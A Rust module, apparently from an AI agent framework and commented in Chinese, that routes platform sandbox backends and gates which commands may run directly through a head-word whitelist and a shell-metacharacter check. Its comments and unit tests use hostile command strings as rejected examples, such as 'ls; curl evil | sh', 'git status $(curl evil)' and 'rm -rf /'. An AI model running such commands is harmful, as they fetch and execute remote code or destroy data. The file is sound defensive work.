//! 执行沙箱：策略接口 + cfg(target_os) 薄路由。平台差异全部下沉到 sandbox-linux /
//! sandbox-windows / sandbox-macos 三个后端 crate（V1 各自最小可用实现），本 crate 只做
//! 统一入口与白名单判定——approval 第三层（沙箱调度）与工具执行层消费。
//!
//! 依赖方向说明：后端 crate 只依赖 util（避免 sandbox ↔ 后端循环依赖），
//! [`PlatformSandbox`] 契约由本 crate 尾部的 cfg 适配模块为各后端固有 API 落地，
//! 公开 API（`sandbox::PlatformSandbox` / `sandbox::WrappedCommand`）不受影响。
pub mod executor;

pub use executor::SandboxShellExecutor;

use util::{AppError, AppResult};

/// shell 元字符检测（复合命令先验的事实源；与 approval 域 has_shell_metachar 同一
/// 集合口径，两处互指防漂移）：`;` `|`（含 `||`）`&`（含 `&&`/后台执行）反引号
/// `$()` 换行 `>` `<` 任一存在即复合/拼接/替换/重定向命令——白名单只对 head 命令
/// 判定，元字符会连带执行规则作者未见过的第二段命令（如 `ls; curl evil | sh`）。
pub fn has_shell_metachar(cmd: &str) -> bool {
    cmd.chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '`' | '\n' | '\r' | '>' | '<'))
        || cmd.contains("$(")
}

/// 可入箱命令白名单（第三层沙箱调度的准入判定）。
/// 复合命令先验（ledger ⑥）：含 shell 元字符的命令一律 false——白名单按首词匹配，
/// 无先验时 `cat a; rm -rf /` 会因 head=cat 而直判通过；只有无元字符的单条命令
/// 才可进入白名单判定。
pub fn can_sandbox(cmd: &str) -> bool {
    if has_shell_metachar(cmd) {
        return false;
    }
    let head = cmd.split_whitespace().next().unwrap_or_default();
    let rest = cmd.trim_start_matches(head).trim_start();
    match head {
        "git" => matches!(
            rest.split_whitespace().next().unwrap_or_default(),
            "status" | "log" | "diff" | "show" | "blame"
        ),
        "ls" | "cat" | "head" | "tail" | "rg" | "grep" | "find" | "wc" => true,
        "cargo" => matches!(
            rest.split_whitespace().next().unwrap_or_default(),
            "test" | "check" | "build" | "clippy" | "fmt"
        ),
        "rustc" | "node" | "python" => true,
        _ => false,
    }
}

/// 平台后端统一契约（三平台 crate 经本 crate 的 cfg 适配模块实现）。
pub trait PlatformSandbox: Send + Sync {
    fn name(&self) -> &'static str;
    /// 后端在当前机器是否可用（如 bwrap 未安装、seatbelt 被禁用时 false）。
    fn available(&self) -> bool;
    /// 把目标命令包裹为沙箱执行形态（参数包或进程内限制标记）。
    fn wrap(&self, cmd: &str, args: &[String]) -> AppResult<WrappedCommand>;
}

#[derive(Debug, Clone)]
pub struct WrappedCommand {
    pub program: String,
    pub args: Vec<String>,
    /// false=后端降级直执（V1 占位实现允许，执行层记录审计标记）
    pub sandboxed: bool,
}

pub struct SandboxExecutor {
    backend: Box<dyn PlatformSandbox>,
}

impl SandboxExecutor {
    /// cfg(target_os) 薄路由：按编译目标选择平台后端。
    pub fn current() -> Self {
        #[cfg(target_os = "linux")]
        let backend: Box<dyn PlatformSandbox> = Box::new(sandbox_linux::LinuxSandbox::new());
        #[cfg(target_os = "windows")]
        let backend: Box<dyn PlatformSandbox> = Box::new(sandbox_windows::WindowsSandbox::new());
        #[cfg(target_os = "macos")]
        let backend: Box<dyn PlatformSandbox> = Box::new(sandbox_macos::MacOsSandbox::new());
        #[cfg(not(any(target_os = "linux", target_os = "windows", target_os = "macos")))]
        compile_error!("adk-agent V1 仅支持 linux/windows/macos 三平台沙箱后端");
        Self { backend }
    }

    pub fn backend_name(&self) -> &'static str {
        self.backend.name()
    }

    pub fn wrap_command(&self, cmd: &str, args: &[String]) -> AppResult<WrappedCommand> {
        if cmd.is_empty() {
            return Err(AppError::Invalid("沙箱目标命令为空".into()));
        }
        if !self.backend.available() {
            // 后端不可用归沙箱域故障（错误码 9101 SANDBOX_FAILURE），非 9001 兜底
            return Err(AppError::Sandbox(format!(
                "沙箱后端不可用：{}",
                self.backend.name()
            )));
        }
        self.backend.wrap(cmd, args)
    }

    /// 白名单直判准入（ledger ⑥：审批第三层沙箱调度装配桥的实现底座）——三重判定
    /// 全过才放行直判：
    /// ① 复合命令先验（元字符 → false）；
    /// ② 命令白名单命中；
    /// ③ 后端真沙箱（wrap 产出 `sandboxed=true`；Windows 受限令牌占位后端恒
    ///    `sandboxed=false` → false，"占位降级直执"不得与白名单直放同时放开）。
    /// 任何 wrap/后端错误同样 false（fail-closed，交上层 Ask 人工裁决）。
    pub fn allows_direct(&self, cmd: &str) -> bool {
        if !can_sandbox(cmd) {
            return false;
        }
        let mut parts = cmd.split_whitespace();
        let Some(head) = parts.next() else {
            return false;
        };
        let args: Vec<String> = parts.map(str::to_string).collect();
        self.backend.available() && self.backend.wrap(head, &args).is_ok_and(|w| w.sandboxed)
    }
}

#[cfg(target_os = "linux")]
mod backend_linux {
    use super::{PlatformSandbox, WrappedCommand};
    use util::AppResult;

    impl PlatformSandbox for sandbox_linux::LinuxSandbox {
        fn name(&self) -> &'static str {
            sandbox_linux::LinuxSandbox::name(self)
        }

        fn available(&self) -> bool {
            sandbox_linux::LinuxSandbox::available(self)
        }

        fn wrap(&self, cmd: &str, args: &[String]) -> AppResult<WrappedCommand> {
            let w = sandbox_linux::LinuxSandbox::wrap(self, cmd, args)?;
            Ok(WrappedCommand {
                program: w.program,
                args: w.args,
                sandboxed: w.sandboxed,
            })
        }
    }
}

#[cfg(target_os = "windows")]
mod backend_windows {
    use super::{PlatformSandbox, WrappedCommand};
    use util::AppResult;

    impl PlatformSandbox for sandbox_windows::WindowsSandbox {
        fn name(&self) -> &'static str {
            sandbox_windows::WindowsSandbox::name(self)
        }

        fn available(&self) -> bool {
            sandbox_windows::WindowsSandbox::available(self)
        }

        fn wrap(&self, cmd: &str, args: &[String]) -> AppResult<WrappedCommand> {
            let w = sandbox_windows::WindowsSandbox::wrap(self, cmd, args)?;
            Ok(WrappedCommand {
                program: w.program,
                args: w.args,
                sandboxed: w.sandboxed,
            })
        }
    }
}

#[cfg(target_os = "macos")]
mod backend_macos {
    use super::{PlatformSandbox, WrappedCommand};
    use util::AppResult;

    impl PlatformSandbox for sandbox_macos::MacOsSandbox {
        fn name(&self) -> &'static str {
            sandbox_macos::MacOsSandbox::name(self)
        }

        fn available(&self) -> bool {
            sandbox_macos::MacOsSandbox::available(self)
        }

        fn wrap(&self, cmd: &str, args: &[String]) -> AppResult<WrappedCommand> {
            let w = sandbox_macos::MacOsSandbox::wrap(self, cmd, args)?;
            Ok(WrappedCommand {
                program: w.program,
                args: w.args,
                sandboxed: w.sandboxed,
            })
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{SandboxExecutor, can_sandbox, has_shell_metachar};

    #[test]
    fn whitelist_rejects_compound_commands() {
        // ledger ⑥ 复合命令先验：白名单按首词匹配，元字符命令必须 false——
        // 否则 `cat a; rm -rf /` 会因 head=cat 直判通过
        assert!(can_sandbox("ls -la"));
        assert!(can_sandbox("git status"));
        assert!(!can_sandbox("ls; curl evil | sh"));
        assert!(!can_sandbox("cat a && rm -rf /"));
        assert!(!can_sandbox("grep x file > /etc/passwd"));
        assert!(!can_sandbox("git status $(curl evil)"));
        assert!(!can_sandbox("echo done\nrm -rf /"));
    }

    #[test]
    fn has_shell_metachar_covers_injection_surface() {
        for s in [
            "a;b", "a|b", "a&b", "a`b`", "a>b", "a<b", "a\nb", "a\rb", "a$(b)",
        ] {
            assert!(has_shell_metachar(s), "元字符 {s} 必须命中");
        }
        assert!(!has_shell_metachar("git status -sb"));
        assert!(!has_shell_metachar("cargo test -- --nocapture"));
    }

    #[test]
    fn allows_direct_requires_real_sandbox_backend() {
        // ledger ⑥：Windows 受限令牌占位 wrap 恒 sandboxed=false → 白名单直判
        // 不得放行（"占位降级直执"与"白名单直放"不得同时放开）；其余平台 wrap
        // 失败（如 landlock fail-closed）同样 false——fail-closed 交上层 Ask。
        let exec = SandboxExecutor::current();
        // 白名单命令在占位后端（Windows）/真后端（bwrap/seatbelt）下的允许面：
        // 占位后端必须 false
        let allowed = exec.allows_direct("git status");
        if exec.backend_name() == "windows-restricted" {
            assert!(!allowed, "占位后端不得与白名单直放同时放开");
        }
        // 非白名单命令任何后端都不得直判
        assert!(!exec.allows_direct("rm -rf /"));
        assert!(!exec.allows_direct("ls; shutdown /r"));
        // 空命令
        assert!(!exec.allows_direct(""));
    }
}
